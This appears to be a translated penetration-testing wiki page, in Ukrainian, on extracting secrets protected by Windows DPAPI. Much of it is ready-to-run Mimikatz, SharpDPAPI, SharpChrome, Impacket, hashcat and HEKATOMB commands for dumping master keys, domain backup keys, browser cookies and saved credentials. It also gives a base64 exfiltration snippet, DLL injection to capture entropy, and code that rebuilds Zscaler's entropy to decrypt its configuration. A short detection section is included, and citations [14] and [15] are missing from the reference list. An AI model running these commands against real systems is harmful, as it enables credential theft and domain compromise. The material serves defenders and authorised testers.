# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI — вилучення паролів

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Що таке DPAPI

Інтерфейс програмування захисту даних (DPAPI) використовується переважно в операційній системі Windows для **симетричного шифрування асиметричних приватних ключів**, використовуючи секрети користувача або системи як важливе джерело ентропії. Такий підхід спрощує шифрування для розробників: він дає змогу шифрувати дані за допомогою ключа, похідного від секретів входу користувача або, у разі системного шифрування, секретів доменної автентифікації системи, тож розробникам не потрібно самостійно забезпечувати захист ключа шифрування.

Найпоширеніший спосіб використання DPAPI — функції **`CryptProtectData` і `CryptUnprotectData`** , які дають змогу програмам шифрувати й розшифровувати дані в контексті безпеки поточного процесу, у якому виконано вхід. За замовчуванням розшифрувати дані може лише той самий користувач або системний контекст, який їх зашифрував.<sup>[[2]](#references)[[3]](#references)</sup>

Ці функції також приймають необов’язковий **параметр ентропії** , який використовується під час шифрування та розшифрування. Для розшифрування даних, захищених із необов’язковою ентропією, потрібне те саме значення ентропії.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Генерація ключів користувача

DPAPI виводить специфічне для користувача значення (часто його називають **попереднім ключем**) з облікових даних користувача. Точний спосіб виведення залежить від облікового запису та версії операційної системи. Наприклад, Impacket намагається використати шлях HMAC-SHA1 на основі дайджесту SHA-1 пароля в UTF-16LE, інший шлях — на основі хешу MD4/NT пароля, а також шлях на основі PBKDF2-SHA256 для захищених користувачів (Protected Users). Саме тому офлайнові інструменти часто можуть вивести потрібні дані як із пароля у відкритому вигляді, так і з доступного NT-хешу.<sup>[[2]](#references)[[10]](#references)</sup>

Це особливо цікаво, оскільки якщо зловмисник отримає хеш пароля користувача, він зможе:

- **Розшифрувати будь-які дані, зашифровані за допомогою DPAPI** ключем цього користувача, не звертаючись до жодного API
- Спробувати офлайн **зламати пароль** , щоб згенерувати правильний ключ DPAPI

Замість створення нового головного ключа для кожного захищеного блоба DPAPI зберігає один або кілька **головних ключів** для кожного користувача. Кожен головний ключ має **GUID** (глобальний унікальний ідентифікатор), а в зашифрованому блобі зазначено, який головний ключ його захищає.<sup>[[2]](#references)</sup>

Головні ключі зберігаються в каталозі **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , де `{SID}` — це ідентифікатор безпеки користувача. Файл головного ключа містить дані, захищені **попереднім ключем** користувача, а для користувачів домену — також дані для відновлення, захищені **резервним ключем домену**.<sup>[[2]](#references)</sup>

Зверніть увагу: **ключ домену, який використовується для шифрування головного ключа, зберігається на контролерах домену й ніколи не змінюється**. Тому, якщо зловмисник отримає доступ до контролера домену, він зможе отримати резервний ключ домену та розшифрувати головні ключі всіх користувачів домену.<sup>[[2]](#references)</sup>

У заголовках зашифрованих блобів міститься **GUID головного ключа** , який використано для шифрування даних.

> [!TIP]
> Зашифровані блоби DPAPI починаються з **`01 00 00 00`**

Пошук головних ключів:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Ось як виглядає набір головних ключів користувача:

![Що таке DPAPI — генерація ключів користувача: ось так виглядає набір головних ключів користувача](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Генерація ключа комп’ютера/системи

Цей ключ використовується комп’ютером для шифрування даних. Він базується на **секреті DPAPI_SYSTEM у LSA** — спеціальному ключі, доступ до якого має лише користувач SYSTEM. Цей ключ використовується для шифрування даних, які мають бути доступними самій системі, наприклад облікових даних на рівні комп’ютера або загальносистемних секретів.<sup>[[2]](#references)</sup>

Зверніть увагу, що для цих ключів **немає резервної копії домену** , тому доступ до них можливий лише локально:

- **Mimikatz** може отримати до нього доступ, вивантаживши секрети LSA за допомогою команди: `mimikatz lsadump::secrets`
- Секрет зберігається в реєстрі, тому адміністратор може **змінити дозволи DACL, щоб отримати до нього доступ**. Шлях у реєстрі: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Також можливе автономне вилучення даних із кущів реєстру. Наприклад, на цільовому комп’ютері з правами адміністратора збережіть кущі та передайте їх:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Потім на комп’ютері для аналізу відновіть секрет DPAPI_SYSTEM LSA з кущів і використайте його для розшифрування об’єктів DPAPI в області комп’ютера (наприклад, облікових даних програм, захищених на рівні комп’ютера, або профілів Wi-Fi):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Приклад DPAPI для Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Дані, захищені DPAPI

Серед персональних даних, захищених DPAPI, є:

- Облікові дані Windows
- Паролі та дані автозаповнення Internet Explorer і Google Chrome
- Паролі облікових записів електронної пошти та внутрішніх FTP-серверів для програм на кшталт Outlook і Windows Mail
- Паролі до спільних папок, ресурсів, бездротових мереж і Windows Vault, зокрема ключі шифрування
- Паролі для підключень до віддаленого робочого стола, .NET Passport і закриті ключі для різних цілей шифрування та автентифікації
- Мережеві паролі, якими керує Credential Manager, і персональні дані в програмах, що використовують CryptProtectData, як-от Skype, MSN Messenger тощо
- Зашифровані блоки даних у реєстрі
- ...

До захищених системою даних належать:
- Паролі Wi-Fi
- ...

Паролі запланованих завдань — це окреме питання, пов’язане із секретами LSA. Завдання, зареєстроване з [типом входу «Пароль»](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type), може зберігати пароль для відновлення доступу локального адміністратора/SYSTEM; завдання S4U або завдання з інтерактивним маркером не свідчить про те, що пароль було збережено. Основний обліковий запис і тип входу завдання є надійнішими ознаками, ніж саме лише ім’я облікового запису запуску.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Варіанти отримання головного ключа

- Якщо користувач має привілеї адміністратора домену, він може отримати доступ до **резервного ключа домену** , щоб розшифрувати всі головні ключі користувачів у домені:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Маючи привілеї локального адміністратора, можна **отримати доступ до пам’яті LSASS** , щоб витягти головні ключі DPAPI всіх користувачів, які ввійшли в систему, і ключ SYSTEM.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Якщо користувач має привілеї локального адміністратора, він може отримати доступ до **секрету LSA DPAPI_SYSTEM** , щоб розшифрувати головні ключі комп’ютера:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Якщо відомий пароль користувача або його хеш NTLM, можна **безпосередньо розшифрувати головні ключі користувача**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Якщо ви ввійшли в систему під обліковим записом користувача, можна запросити в контролера домену **резервний ключ для розшифрування головних ключів через RPC**. Якщо ви локальний адміністратор і користувач увійшов у систему, для цього можна **викрасти його маркер сеансу** :

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Список сховищ Vault

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Доступ до зашифрованих DPAPI даних

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Пошук зашифрованих DPAPI даних

Типові **захищені файли** користувачів розташовані тут:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Також спробуйте замінити `\Roaming\` на `\Local\` у наведених вище шляхах.

Приклади переліку:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) може знаходити зашифровані DPAPI-об’єкти у файловій системі, реєстрі та об’єкти B64:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Зверніть увагу, що [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (із того самого репозиторію) можна використовувати для розшифрування конфіденційних даних, як-от файлів cookie, за допомогою DPAPI.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Швидкі рецепти для Chromium/Edge/Electron (SharpChrome)

- Поточний користувач: інтерактивне розшифрування збережених облікових даних/файлів cookie (працює навіть із прив’язаними до програми файлами cookie в Chrome 127+, оскільки додатковий ключ отримується з Диспетчера облікових даних користувача під час запуску в контексті користувача):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Автономний аналіз, коли у вас є лише файли. Спочатку витягніть ключ стану AES із профілю «Local State», а потім використайте його для розшифрування бази даних файлів cookie:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Перевірка на рівні домену/віддаленої системи, якщо у вас є резервний ключ домену DPAPI (PVK) і права адміністратора на цільовому вузлі:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Якщо у вас є попередній ключ/ключ облікових даних DPAPI користувача (з LSASS), можна пропустити підбір пароля й одразу розшифрувати дані профілю:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Примітки
- У новіших збірках Chrome/Edge певні файли cookie можуть зберігатися із шифруванням «App-Bound». Розшифрувати ці файли cookie автономно неможливо без додаткового ключа App-Bound; запустіть SharpChrome в контексті цільового користувача, щоб отримати його автоматично. Див. допис у блозі про безпеку Chrome, посилання на який наведено нижче.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Доступ до ключів і даних

- **Використовуйте SharpDPAPI** , щоб отримати облікові дані з файлів, зашифрованих DPAPI у поточному сеансі:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Отримайте відомості про облікові дані** , як-от зашифровані дані та guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Отримайте доступ до головних ключів**:

Розшифруйте головний ключ користувача, запитавши **резервний ключ домену** через RPC:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

Інструмент **SharpDPAPI** також підтримує такі аргументи для розшифрування головного ключа (зверніть увагу, що можна використовувати `/rpc`, щоб отримати резервний ключ домену, `/password` — щоб використати пароль у відкритому вигляді, або `/pvk` — щоб указати файл закритого ключа домену DPAPI...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Розшифруйте дані за допомогою головного ключа**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

Інструмент **SharpDPAPI** також підтримує такі аргументи для розшифрування `credentials|vaults|rdg|keepass|triage|blob|ps` (зверніть увагу, що можна використовувати `/rpc`, щоб отримати резервний ключ домену, `/password` — щоб використати пароль у відкритому вигляді, `/pvk` — щоб указати файл закритого ключа домену DPAPI, `/unprotect` — щоб використати сеанс поточного користувача...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Безпосереднє використання попереднього ключа/ключа облікових даних DPAPI (пароль не потрібен)

Якщо вам вдасться зняти дамп LSASS, Mimikatz часто показує ключ DPAPI для кожного входу в систему, який можна використати для розшифрування головних ключів користувача, не знаючи пароля у відкритому вигляді. Передайте це значення безпосередньо інструменту:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Розшифруйте дані за допомогою **сеансу поточного користувача**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Офлайн-розшифрування за допомогою Impacket dpapi.py

Якщо у вас є SID і пароль (або NT-хеш) користувача-жертви, ви можете повністю офлайн розшифрувати головні ключі DPAPI та об’єкти Credential Manager за допомогою dpapi.py з Impacket.<sup>[[10]](#references)[[11]](#references)</sup>

- Визначте артефакти на диску:
  - Об’єкт(и) Credential Manager: %APPDATA%\Microsoft\Credentials\<hex>
  - Відповідний головний ключ: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Якщо засоби передавання файлів працюють нестабільно, закодуйте файли на хості в base64 і скопіюйте результат:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Розшифруйте головний ключ за допомогою SID і пароля/хешу користувача:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Використайте розшифрований головний ключ, щоб розшифрувати об’єкт облікових даних:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Цей робочий процес часто дає змогу відновити облікові дані домену, збережені програмами за допомогою Windows Credential Manager, зокрема облікові записи адміністраторів (наприклад, `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Обробка необов’язкової ентропії («ентропії сторонніх розробників»)

Деякі програми передають додаткове значення **ентропії** до `CryptProtectData`. Без цього значення об’єкт неможливо розшифрувати, навіть якщо відомий правильний головний ключ. Тому отримання ентропії є необхідним для роботи з обліковими даними, захищеними таким чином (наприклад, у Microsoft Outlook і деяких VPN-клієнтах).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) — це DLL у режимі користувача, яка перехоплює функції DPAPI у цільовому процесі та непомітно записує всі передані необов’язкові значення ентропії. Запуск EntropyCapture у режимі **впровадження DLL** для таких процесів, як `outlook.exe` або `vpnclient.exe`, створить файл, який зіставляє кожен буфер ентропії з процесом, що його викликав, і об’єктом. Зібрану ентропію згодом можна передати до **SharpDPAPI** (`/entropy:`) або **Mimikatz** (`/entropy:<file>`) для розшифрування даних.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Злам майстер-ключів офлайн (Hashcat і DPAPISnoop)

Microsoft запровадила формат майстер-ключа **контексту 3** , починаючи з Windows 10 v1607 (2016). У версії `hashcat` v6.2.6 (грудень 2023 року) з’явилися режими хешування **22100** (майстер-ключ DPAPI v1, контекст ), **22101** (контекст 1) і **22102** (контекст 3), які дають змогу підбирати паролі користувачів безпосередньо з файла майстер-ключа з прискоренням GPU. Тому зловмисники можуть здійснювати атаки за словником або перебором, не взаємодіючи з цільовою системою.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) автоматизує цей процес:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Інструмент також може аналізувати блоки облікових даних і сховища, розшифровувати їх за допомогою зламаних ключів і експортувати паролі у відкритому вигляді.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Доступ до даних інших комп’ютерів

У **SharpDPAPI і SharpChrome** можна вказати параметр **`/server:HOST`** , щоб отримати доступ до даних віддаленого комп’ютера. Звісно, потрібно мати доступ до цього комп’ютера; у наведеному нижче прикладі передбачається, що **відомий ключ резервного копіювання домену**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Підключення до бази даних сервера звітів SSRS

На вузлі SQL Server Reporting Services (SSRS) у файлі `RSReportServer.config` може зберігатися зашифрований `<Dsn>` для бази даних сервера звітів.<sup>[[15]](#references)</sup> SSRS захищає ці параметри підключення за допомогою **ключа рівня локального комп’ютера**; облікові дані для зовнішніх джерел даних звітів натомість шифруються в базі даних сервера звітів її симетричним ключем.<sup>[[14]](#references)</sup>

У описаному випадку зловмисник отримав `Dsn` і спробував розшифрувати його байти після декодування Base64 за допомогою `ProtectedData.Unprotect` з областю дії `LocalMachine`.<sup>[[13]](#references)</sup>

Маючи доступ на читання до файла конфігурації SSRS на комп’ютері, який його захищав, знайдіть фактичний шлях до екземпляра й перевірте значення. Приклад шляху наведено для SSRS 2017 і новіших версій; для захисту на рівні комп’ютера не потрібен контекст облікового запису служби SSRS.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Порожній або відсутній `Dsn` не містить нічого, що можна було б розшифрувати цим способом.<sup>[[15]](#references)</sup> Рядок підключення після розшифрування **не** обов’язково містить пароль, який можна повторно використати: SSRS може використовувати свій обліковий запис служби, або для налаштованого доменного облікового запису можуть бути окремо задані параметри `LogonUser`, `LogonDomain` і `LogonCred`.<sup>[[15]](#references)</sup> Копіювання лише зашифрованого значення на інший комп’ютер не надає йому ключ захисту вихідного вузла.<sup>[[14]](#references)</sup>

Про інші способи доступу до SQL Server див. [тестування на проникнення MSSQL](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Інші інструменти

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) — це інструмент, який автоматизує отримання списку всіх користувачів і комп’ютерів з каталогу LDAP, а також вилучення резервного ключа контролера домену через RPC. Потім скрипт визначає IP-адреси всіх комп’ютерів і запускає smbclient на кожному з них, щоб отримати всі блоки DPAPI усіх користувачів і розшифрувати їх за допомогою резервного ключа домену.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

За отриманим з LDAP списком комп’ютерів можна знайти кожну підмережу, навіть якщо ви про неї не знали !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) може автоматично вилучати секрети, захищені DPAPI. У версії 2.x з’явилися такі можливості:<sup>[[9]](#references)</sup>

* Паралельне збирання blob-об’єктів із сотень хостів
* Розбір головних ключів **контексту 3** та інтеграція з автоматичним зламуванням за допомогою Hashcat
* Підтримка зашифрованих cookie Chrome «App-Bound» (див. наступний розділ)
* Новий режим **`--snapshot`** для багаторазового опитування кінцевих точок і порівняння новостворених blob-об’єктів 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) — парсер файлів головних ключів, облікових даних і сховищ, написаний на C#, який може виводити дані у форматах Hashcat/JtR і за потреби автоматично запускати зламування. Він повністю підтримує формати головних ключів комп’ютера й користувача аж до Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Типові ознаки виявлення

- Доступ до файлів у `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` та інших каталогах, пов’язаних із DPAPI.
    - Особливо з мережевої папки, наприклад **C$** або **ADMIN$**.
- Використання **Mimikatz**, **SharpDPAPI** або подібних інструментів для доступу до пам’яті LSASS чи дампу головних ключів.
- Подія **4662**: *Виконано операцію над об’єктом* — її можна співвіднести з доступом до об’єкта **`BCKUPKEY`** .
- Подія **4673/4674** , коли процес запитує *SeTrustedCredManAccessPrivilege* (Диспетчер облікових даних)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Уразливості та зміни в екосистемі за 2023–2025 роки

* **CVE-2023-36004 — підміна захищеного каналу Windows DPAPI** (листопад 2023 року). Зловмисник із доступом до мережі міг змусити члена домену отримати шкідливий резервний ключ DPAPI, що давало змогу розшифрувати головні ключі користувачів. Виправлено в сукупному оновленні за листопад 2023 року — адміністраторам слід переконатися, що контролери домену та робочі станції повністю оновлені.<sup>[[4]](#references)</sup>
* **Шифрування cookie «App-Bound» у Chrome 127** (липень 2024 року) замінило застарілий захист лише за допомогою DPAPI додатковим ключем, що зберігається в **Диспетчері облікових даних** користувача. Тепер для офлайн-розшифрування cookie потрібні і головний ключ DPAPI, і **ключ App-Bound, загорнутий у GCM**. SharpChrome v2.3 і DonPAPI 2.x можуть відновити додатковий ключ під час роботи в контексті користувача.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Практичний приклад: Zscaler Client Connector — власна ентропія, похідна від SID

Zscaler Client Connector зберігає кілька файлів конфігурації в `C:\ProgramData\Zscaler` (наприклад, `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Кожен файл зашифровано за допомогою **DPAPI (область комп’ютера)** , але постачальник використовує **власну ентропію** , яку *обчислюють під час виконання* , а не зберігають на диску.<sup>[[1]](#references)</sup>

Ентропію відновлюють із двох складових:

1. Вбудований у `ZSACredentialProvider.dll` секрет із жорстко заданим значенням.
2. **SID** облікового запису Windows, до якого належить конфігурація.

Алгоритм, реалізований у DLL, еквівалентний такому:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Оскільки секрет вбудовано в DLL, яку можна прочитати з диска, **будь-який локальний зловмисник із правами SYSTEM може відтворити ентропію для будь-якого SID** і розшифрувати блоби офлайн:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Після розшифрування відкривається повна конфігурація JSON, зокрема всі **перевірки стану пристрою** та очікувані значення для них — ця інформація дуже цінна під час спроб обійти перевірки на боці клієнта.

> ПОРАДА: інші зашифровані артефакти (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) захищені за допомогою DPAPI **без** ентропії (`16` нульових байтів). Тому їх можна розшифрувати безпосередньо за допомогою `ProtectedData.Unprotect`, щойно буде отримано привілеї SYSTEM.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Synacktiv — Чи варто довіряти нульовій довірі? Обхід перевірок стану Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [Секрети DPAPI. Аналіз безпеки та відновлення даних у DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Читання зашифрованих DPAPI секретів за допомогою Mimikatz і C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 — уразливість підміни Windows DPAPI (інтерфейсу програмування застосунків захисту даних)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Підвищення безпеки файлів cookie Chrome у Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: просте вилучення додаткової ентропії DPAPI](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Примітки до випуску hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop — репозиторій GitHub](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 — сторінка проєкту на PyPI](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket — dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: зловживання ACL в AD, злам Argon2 у KeePassXC та розшифрування DPAPI для отримання прав адміністратора контролера домену](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome — використання та параметри](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI у реальних умовах: використання ШІ в атаках на організації](https://securelist.com/tr/cyberstrikeai-attacks/121715)
